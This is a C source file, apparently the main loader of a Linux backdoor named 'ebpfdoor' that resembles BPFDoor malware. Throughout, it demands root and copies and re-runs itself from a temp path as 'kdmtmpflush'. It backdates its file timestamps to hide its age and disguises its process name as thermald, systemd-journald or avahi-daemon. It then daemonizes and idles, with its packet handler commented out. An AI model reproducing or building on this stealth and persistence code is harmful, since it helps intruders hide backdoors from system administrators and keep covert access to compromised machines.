#include "ebpfdoor.h"
#include "stealth.h"
#include "packet.h"

#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>
#include <signal.h>
#include <sys/wait.h>
#include <fcntl.h>

int current_pid = 0;

static void cleanup() {
    if (getpid() == current_pid) {
        unlink(PID_PATH);
    }

    _exit(EXIT_SUCCESS);
}

static void on_terminate() {
    cleanup();
}

static void init_signal_handler() {
    atexit(cleanup);
    signal(SIGTERM, on_terminate);
    return;
}

static void sig_child(int signo) {
    signo = signo; // suppress unused parameter warning
    signal(SIGCHLD, sig_child);
    waitpid(-1, NULL, WNOHANG);
    return;
}

int main(int argc, char *argv[]) {
    char* self[] = {
        "/usr/bin/thermald --systemd --dbus-enable --adaptive",
        "/usr/lib/systemd/systemd-journald",
        "avahi-daemon: chroot helper",
    };

    if (access(PID_PATH, R_OK) == 0) {
        exit(0);
    }

    if (getuid() != 0) {
        return 0;
    }

    if (argc == 1) {

        if (exec_on_temp(argv[0], "kdmtmpflush") == 0) {
            _exit(0);
        }

        _exit(-1);
    }

    srand(time(NULL));

#ifdef MANUAL_CUSTOM_TIME
    set_custom_time(argv[0], MANUAL_CUSTOM_TIME, MANUAL_CUSTOM_TIME);
#else
    set_custom_time(argv[0], 1225394236, 1225394236);
#endif

#ifdef MANUAL_CUSTOM_PROCESS_NAME
    set_process_name(argc, argv, MANUAL_CUSTOM_PROCESS_NAME);
#else
    set_process_name(argc, argv, self[rand()%sizeof(self)/sizeof(self[0])]);
#endif

    if (fork()) {
        exit(0);
    }
    init_signal_handler();
    signal(SIGCHLD, sig_child);
    current_pid = getpid();

    close(open(PID_PATH, O_CREAT | O_WRONLY, 0644));

    signal(SIGCHLD, SIG_IGN);
    setsid();

    // packet_handler();

    while (1) {
        sleep(1);
    }

    return 0;
}